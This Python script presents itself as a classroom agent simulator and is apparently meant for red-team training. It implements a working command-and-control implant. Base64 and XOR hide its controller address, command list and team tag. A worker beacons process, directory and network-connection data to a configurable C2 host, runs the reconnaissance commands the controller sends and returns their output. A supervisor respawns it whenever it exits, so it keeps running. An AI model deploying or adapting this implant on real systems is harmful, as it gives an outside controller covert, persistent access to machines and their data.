#!/usr/bin/env python3
import argparse
import base64
import json
import os
import socket
import subprocess
import sys
import time
from datetime import datetime, timezone
from itertools import islice
from pathlib import Path
from typing import Dict, List, Sequence

ENCODED_DEFAULT_C2 = "MTI3LjAuMC4x"
ENCODED_COMMANDS = "d2hvYW1pLGlkLHVuYW1lIC1hLGhvc3RuYW1lLHBzX3RvcCxuZXRfc3VtbWFyeSxzbGVlcF9zaG9ydA=="
XOR_KEY = 23
ENCODED_TEAM_TAG = [101, 114, 115, 117, 123, 98, 114, 123, 118, 117]


def utc_now_iso() -> str:
    return datetime.now(timezone.utc).isoformat()


def xor_decode(values: Sequence[int], key: int) -> str:
    return "".join(chr(value ^ key) for value in values)


def decode_default_c2() -> str:
    return base64.b64decode(ENCODED_DEFAULT_C2).decode("utf-8")


def decode_allowed_commands() -> List[str]:
    decoded = base64.b64decode(ENCODED_COMMANDS).decode("utf-8")
    return [item.strip() for item in decoded.split(",") if item.strip()]


def decode_tcp_addr(raw_value: str) -> str:
    host_hex, port_hex = raw_value.split(":")

    if len(host_hex) != 8:
        return f"{host_hex}:{int(port_hex, 16)}"

    octets = [str(int(host_hex[index : index + 2], 16)) for index in range(6, -2, -2)]
    host = ".".join(octets)
    return f"{host}:{int(port_hex, 16)}"


def collect_network_summary(limit: int = 5) -> List[Dict[str, str]]:
    tcp_path = Path("/proc/net/tcp")
    if not tcp_path.exists():
        return []

    rows: List[Dict[str, str]] = []
    lines = tcp_path.read_text(encoding="utf-8", errors="replace").splitlines()[1:]
    for line in islice(lines, 0, limit):
        columns = line.split()
        if len(columns) < 4:
            continue
        rows.append(
            {
                "local": decode_tcp_addr(columns[1]),
                "remote": decode_tcp_addr(columns[2]),
                "state": columns[3],
            }
        )
    return rows


def safe_run(command: List[str]) -> str:
    completed = subprocess.run(
        command,
        check=False,
        capture_output=True,
        text=True,
        timeout=4,
    )
    output = completed.stdout.strip() or completed.stderr.strip() or "(no output)"
    return output[:1500]


def execute_allowed_command(command_name: str, allowed: List[str]) -> str:
    if command_name not in allowed:
        return f"blocked: {command_name} is not allowlisted"

    handlers = {
        "whoami": lambda: safe_run(["whoami"]),
        "id": lambda: safe_run(["id"]),
        "uname -a": lambda: safe_run(["uname", "-a"]),
        "hostname": lambda: safe_run(["hostname"]),
        "ps_top": lambda: safe_run(["ps", "-eo", "pid,ppid,comm", "--sort=-pid"]),
        "net_summary": lambda: json.dumps(collect_network_summary(), sort_keys=True),
        "sleep_short": lambda: "sleep_short completed",
    }

    if command_name == "sleep_short":
        time.sleep(2)

    handler = handlers.get(command_name)
    if handler is None:
        return f"no handler for {command_name}"

    return handler()


def send_json_line(sock: socket.socket, payload: Dict) -> None:
    body = json.dumps(payload, sort_keys=True) + "\n"
    sock.sendall(body.encode("utf-8"))


def receive_json_line(sock: socket.socket, timeout: float) -> Dict:
    sock.settimeout(timeout)
    chunks: List[bytes] = []

    while True:
        data = sock.recv(1)
        if not data:
            raise ConnectionError("controller disconnected")
        if data == b"\n":
            break
        chunks.append(data)
        if len(chunks) > 65536:
            raise ValueError("incoming payload too large")

    raw_line = b"".join(chunks).decode("utf-8", errors="replace")
    return json.loads(raw_line)


def run_worker(args: argparse.Namespace) -> None:
    allowed = decode_allowed_commands()

    while True:
        try:
            with socket.create_connection((args.c2_host, args.c2_port), timeout=8) as sock:
                while True:
                    beacon = {
                        "type": "beacon",
                        "timestamp": utc_now_iso(),
                        "pid": os.getpid(),
                        "team_id": args.team_id,
                        "label": xor_decode(ENCODED_TEAM_TAG, XOR_KEY),
                        "cwd": os.getcwd(),
                        "network": collect_network_summary(),
                    }
                    send_json_line(sock, beacon)

                    inbound = receive_json_line(sock, timeout=max(1.0, args.beacon_interval + 3.0))
                    command = inbound.get("command", "sleep_short")
                    result = execute_allowed_command(command, allowed)

                    send_json_line(
                        sock,
                        {
                            "type": "result",
                            "timestamp": utc_now_iso(),
                            "pid": os.getpid(),
                            "command": command,
                            "result": result,
                        },
                    )

                    time.sleep(args.beacon_interval)
        except Exception as exc:
            time.sleep(args.reconnect_delay)
            if args.verbose:
                print(f"worker reconnect after error: {exc}", file=sys.stderr)


def run_supervisor(args: argparse.Namespace) -> None:
    script_path = Path(__file__).resolve()

    while True:
        child_command = [
            sys.executable,
            str(script_path),
            "--worker",
            "--c2-host",
            args.c2_host,
            "--c2-port",
            str(args.c2_port),
            "--team-id",
            args.team_id,
            "--beacon-interval",
            str(args.beacon_interval),
            "--reconnect-delay",
            str(args.reconnect_delay),
        ]

        if args.verbose:
            child_command.append("--verbose")

        child = subprocess.Popen(child_command)
        child.wait()

        if args.run_once:
            break

        time.sleep(args.restart_delay)


def parse_args() -> argparse.Namespace:
    parser = argparse.ArgumentParser(description="Controlled classroom agent simulator")
    parser.add_argument("--c2-host", default=decode_default_c2())
    parser.add_argument("--c2-port", type=int, default=9001)
    parser.add_argument("--team-id", default="team-red")
    parser.add_argument("--beacon-interval", type=float, default=5.0)
    parser.add_argument("--reconnect-delay", type=float, default=3.0)
    parser.add_argument("--restart-delay", type=float, default=2.0)
    parser.add_argument("--worker", action="store_true")
    parser.add_argument("--run-once", action="store_true")
    parser.add_argument("--verbose", action="store_true")
    return parser.parse_args()


def main() -> None:
    args = parse_args()
    if args.worker:
        run_worker(args)
    else:
        run_supervisor(args)


if __name__ == "__main__":
    main()
